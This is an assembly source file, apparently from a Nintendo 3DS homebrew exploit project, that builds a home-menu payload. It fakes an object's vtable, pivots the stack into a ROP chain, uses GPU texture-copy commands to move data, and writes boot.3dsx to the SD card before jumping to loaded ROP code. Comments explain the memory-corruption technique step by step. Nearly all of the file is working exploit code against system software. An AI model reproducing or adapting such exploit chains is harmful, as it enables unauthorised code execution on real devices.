.nds

.include "../build/constants.s"

.create "menu_payload_loadropbin.bin",0x0

.include "menu_include.s"

MENU_OBJECT_LOC equ 0xBABE0000 ; for relocation

; basically we overwrite an object's data to get home menu to do what we want
; first we overwrite the vtable pointer so that we can get the code to jump to where we want
; the method we use for that is located at vtable + 0x8
; with that we can put a in our vtable to our stack pivot
; our stack pivot works by loading a bunch of registers from [r4]
; fortunately we know r4 = object + 0x4, so we manufacture our object accordingly
; and then we get ROP under home menu !

.orga 0x0

	object:
		.word MENU_OBJECT_LOC + vtable - object ; pointer to manufactured vtable, and new sp
		.word ROP_MENU_POP_PC ; pc (pop {pc} to jump to ROP)

		.word 0xDEADCAFE ; filler to avoid having stuff overwritten
		.word 0xDEADCAFE ; filler to avoid having stuff overwritten
		.word 0xDEADCAFE ; filler to avoid having stuff overwritten
		.word 0xDEADCAFE ; filler to avoid having stuff overwritten

	vtable: ; also initial ROP
		.word ROP_MENU_POP_R4R5PC ; pop {r4, r5, pc} : skip pivot
			.word 0xDEADBABE ; r4 (garbage)
			.word ROP_MENU_STACK_PIVOT ; stack pivot ; also r5 (garbage)
	rop:
		sleep 100*1000000,0

        ;mount_sdmc ROP_MENU_MNT
		;fopen MENU_LOADEDROP_BUFADR-0x100,ROP_MENU_FNAME,1
		;fread MENU_LOADEDROP_BUFADR-0x100,MENU_LOADEDROP_BUFADR-0xE0, MENU_LOADEDROP_BUFADR,0x10110

		gsp_acquire_right
        send_gx_cmd MENU_OBJECT_LOC + gxCommandGetRopbinFor3dsx - object
		sleep 10*1000*1000, 0x00000000
        gsp_release_right

        

        mount_sdmc ROP_MENU_MNT
        fopen MENU_LOADEDROP_BUFADR-0x100, MENU_OBJECT_LOC + payload_boot3dsx_filename - object, 0x6
		fseek MENU_LOADEDROP_BUFADR-0x100, 0, 0
		fwrite MENU_LOADEDROP_BUFADR-0x100, MENU_LOADEDROP_BUFADR-0xE0, MENU_LOADEDROP_BUFADR , BOOT3DSX_SIZE, 0x1
		fclose MENU_LOADEDROP_BUFADR-0x100

        gsp_acquire_right
        send_gx_cmd MENU_OBJECT_LOC + gxCommandGetRopbin - object
		sleep 10*1000*1000, 0x00000000
        gsp_release_right

		jump_sp MENU_LOADEDROP_BUFADR ; sp
    
    payload_boot3dsx_filename:
		; "YS:/boot.3dsx" in UTF-16LE
		.halfword 0x0059, 0x0053, 0x003A, 0x002F, 0x0062, 0x006F, 0x006F, 0x0074, 0x002E, 0x0033, 0x0064, 0x0073, 0x0078, 0x0000
	.align 0x4

	gxCommandGetRopbin:
		.word 0x01000004 ; command header (SetTextureCopy)
		.word 0xFADE0001 ; source address (patched by cn_initial)
		.word MENU_LOADEDROP_BUFADR ; destination address
		.word 0xFADE0002 ; size (patched by cn_initial)
		.word 0x00000000 ; dim in
		.word 0x00000000 ; dim out
		.word 0x00000008 ; flags
		.word 0x00000000 ; unused
    gxCommandGetRopbinFor3dsx:
		.word 0x01000004 ; command header (SetTextureCopy)
		.word 0xFADE0003 ; source address (patched by cn_initial)
		.word MENU_LOADEDROP_BUFADR ; destination address
		.word BOOT3DSX_SIZE ; size (patched by cn_initial)
		.word 0x00000000 ; dim in
		.word 0x00000000 ; dim out
		.word 0x00000008 ; flags
		.word 0x00000000 ; unused
	rop_offset:
		.word rop - object

.Close
